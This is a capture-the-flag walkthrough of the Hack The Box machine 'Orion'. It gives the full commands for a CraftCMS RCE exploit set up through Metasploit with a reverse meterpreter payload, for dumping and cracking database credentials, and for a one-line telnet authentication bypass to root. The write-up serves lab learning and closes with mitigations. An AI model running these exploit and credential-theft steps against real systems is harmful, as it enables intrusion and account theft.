# Orion

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release / Retired** | 2026-07-23 |
| **Date solved** | 2026-12-11 |
| **IP** | 10.129.244.146 |

## Summary

Orion is an Easy Linux machine running SSH and an nginx web server hosting a CraftCMS instance under the virtual host `orion.htb`. Initial access was gained by exploiting an unauthenticated RCE vulnerability in CraftCMS (CVE-2025-32432), which required forcing the exploit and manually setting the correct virtual host. From the resulting `www-data` shell, database credentials were recovered from the application's `.env` file, which allowed direct access to the MySQL/MariaDB database and the extraction of the admin user's bcrypt password hash. The hash was cracked offline with hashcat and rockyou.txt, yielding valid SSH credentials for the `adam` user. Local enumeration on the box revealed an outdated telnet service (v2.7) vulnerable to a critical authentication bypass (CVE-2026-24061), which was exploited to obtain a root shell.

**Attack chain:** CraftCMS unauthenticated RCE (CVE-2025-32432) → `www-data` shell → `.env` file disclosure → MySQL credential reuse → admin bcrypt hash dump → hash cracked via hashcat → SSH as `adam` → vulnerable telnet service (CVE-2026-24061) → root shell.

## Tools used

- nmap
- ffuf
- Metasploit (`msfconsole`)
- MySQL / MariaDB client
- hashcat
- SSH
- telnet

## Enumeration

### Port scan

```
nmap -sC -sV -p- -T4 -oN nmapscans/orion_machine 10.129.244.146
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | | |
| 80 | HTTP | nginx | Redirects to `orion.htb` (name-based virtual hosting) |

### Service enumeration

Accessing the target's IP over HTTP redirected to the domain `orion.htb`, which required adding a matching entry to `/etc/hosts` to resolve correctly.

Manual browsing of the site revealed nothing of immediate interest, so directory brute-forcing was used:

```
ffuf -u http://orion.htb/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```

Results:

```
admin                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 691ms]
assets                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 795ms]
index                   [Status: 200, Size: 12272, Words: 1076, Lines: 386, Duration: 839ms]
index.html              [Status: 200, Size: 9689, Words: 2708, Lines: 183, Duration: 812ms]
index.php               [Status: 200, Size: 12272, Words: 1076, Lines: 386, Duration: 849ms]
logout                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 770ms]
```

`/admin` redirected to `/admin/login`, which disclosed the CraftCMS version in use: **5.6.16**.

## Foothold

### Vulnerability

Searching Metasploit for CraftCMS exploits (`search craftcms`) surfaced a module for:

**CVE-2025-32432** – an unauthenticated remote code execution vulnerability affecting Craft CMS versions 3.0.0–3.9.15, 4.0.0–4.14.15, and 5.0.0–5.6.17.

### Exploitation

Using the Metasploit module:

```
show options
set LHOST 10.10.14.75
set RHOSTS 10.129.244.146
set PAYLOAD php/meterpreter/reverse_tcp
run          # failed
set ForceExploit true
run          # failed
set VHOST orion.htb
run          # succeeded
```

The initial attempts failed because the module's built-in vulnerability check did not confirm the target by default, and because the target used name-based virtual hosting — setting `VHOST` to `orion.htb` alongside `ForceExploit true` was required for the exploit to succeed.

A meterpreter session was established, and `getuid` confirmed execution as `www-data`.

## Privilege escalation: user

Since the application was PHP-based, the `.env` file (commonly used to store configuration secrets) was searched for:

```
find /var/www -name ".env" 2>/dev/null
```

This located the file at `/var/www/html/craft/.env`, which contained MySQL database credentials.

Direct shell commands against the database were unreliable from the default meterpreter `shell`, so a proper interactive PTY shell was spawned instead:

```
execute -f python3 -a "-c 'import pty; pty.spawn(\"/bin/bash\")'" -i
```

With the PTY shell, the database was accessed:

```
mysql -u root -p'SuperSecureCraft123Pass!' orion
```

From inside the `orion` database, the admin credentials were dumped:

```sql
SELECT id, username, password FROM users;
```

```
+----+----------+----------------+--------------------------------------------------------------+
| id | username | email          | password                                                     |
+----+----------+----------------+--------------------------------------------------------------+
|  1 | admin    | adam@orion.htb | $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS |
+----+----------+----------------+--------------------------------------------------------------+
```

The `$2y$` prefix identified the hash as **bcrypt**. The hash was cracked offline:

```
echo '$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS' > orion_hash.txt
hashcat -m 3200 -a 0 orion_hash.txt /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt
```

This recovered the plaintext password, which matched the `adam` account's SSH credentials. SSH access was then obtained:

```
ssh adam@orion.htb
```

The first (user) flag was retrieved from this account.

## Privilege escalation: root

Further enumeration as `adam` (using `netcat`, `systemctl`, and `ss -tulpn`) revealed a telnet service listening on port 23. Checking its version:

```
telnet --version
```

showed **telnet 2.7**. Researching known issues for this version identified:

**CVE-2026-24061** – a critical authentication bypass vulnerability allowing unauthenticated remote attackers to obtain a root shell.

Exploitation was straightforward:

```
USER='-f root' telnet -a 127.0.0.1
```

Here, the `USER` environment variable was set to `-f root`, and `telnet -a` was used to auto-login using the local username — which, combined with the vulnerable version, bypassed authentication and granted a root shell. The root flag was then retrieved.

## Lessons learned

- Name-based virtual hosting can cause exploit modules to silently fail against the wrong host context; explicitly setting `VHOST` was required.
- `.env` files are a common and high-value source of credential disclosure in PHP applications and should always be checked for during foothold enumeration.
- Weak/reused bcrypt-protected passwords remain crackable with common wordlists (rockyou.txt) despite bcrypt's cost factor.
- Outdated, unpatched services (telnet 2.7) exposed only on localhost can still provide a critical privilege escalation path once a foothold is achieved.

## Mitigations

- Patch CraftCMS to a version beyond 5.6.17 (or the relevant fixed version for the deployed branch) to remediate CVE-2025-32432.
- Store secrets outside of web-root-accessible `.env` files, or restrict file permissions/web server access to prevent disclosure.
- Enforce strong, unique passwords and avoid reuse between application and system accounts.
- Remove or upgrade the vulnerable telnet service (replace with SSH-only remote access where possible) to remediate CVE-2026-24061.
- Restrict local services like telnet to require authentication that cannot be bypassed via environment variable manipulation.

## References

- CVE-2025-32432 (CraftCMS unauthenticated RCE)
- CVE-2026-24061 (telnet 2.7 authentication bypass)

*Flags intentionally omitted.*
